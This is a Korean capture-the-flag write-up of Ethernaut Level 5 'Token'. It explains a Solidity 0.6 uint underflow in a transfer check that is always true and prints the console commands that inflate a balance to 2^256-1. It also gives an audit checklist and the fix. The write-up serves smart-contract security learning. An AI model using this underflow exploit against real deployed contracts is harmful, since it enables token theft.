# Ethernaut Level 5: Token

> 한 줄 요약: **0.6에서는 uint 뺄셈이 언더플로하면 최댓값으로 감긴다. `uint >= 0` 검사는 항상 참이라 아무것도 안 막는다.**

## 목표
처음 받은 토큰 20개보다 훨씬 많이 갖기

## 코드 (핵심)
```solidity
pragma solidity ^0.6.0;
function transfer(address _to, uint _value) public returns (bool) {
    require(balances[msg.sender] - _value >= 0);
    balances[msg.sender] -= _value;
    balances[_to] += _value;
    return true;
}
```

## 생각 순서
1. uint는 음수가 없다 → `... - _value >= 0`은 **항상 참**. 검사하는 척만 하는 require.
2. 0.6은 오버/언더플로를 막지 않는다 → 2²⁵⁶을 한 바퀴로 **감긴다** (주행거리계 000000에서 뒤로 → 999999). −1 → 최댓값, −2 → 최댓값 −1.
3. 20개인데 21개를 보내면 20 − 21 = −1 → `type(uint256).max`.

## 풀이 (콘솔)
```js
(await contract.balanceOf(player)).toString()      // '20'
await contract.transfer(contract.address, 21)      // 받는 주소는 나만 아니면 아무거나
(await contract.balanceOf(player)).toString()
// '115792089237316195423570985008687907853269984665640564039457584007913129639935' = 2^256 - 1
```

## 감사 체크
- 0.8 미만인데 SafeMath 없이 `+ - *` 하지 않나
- 0.8 이상이라도 `unchecked { }` 안에서 하지 않나
- **항상 참/거짓인 조건**(uint >= 0 등)이 보이면 의심
- 고치는 법: 0.8 이상 또는 SafeMath, 조건은 `require(balances[msg.sender] >= _value)`

## 리포트 한 줄
**[H-1] `Token::transfer` checks `balance - value >= 0`, which is always true for uint, so sending more than the balance underflows it to `type(uint256).max`**
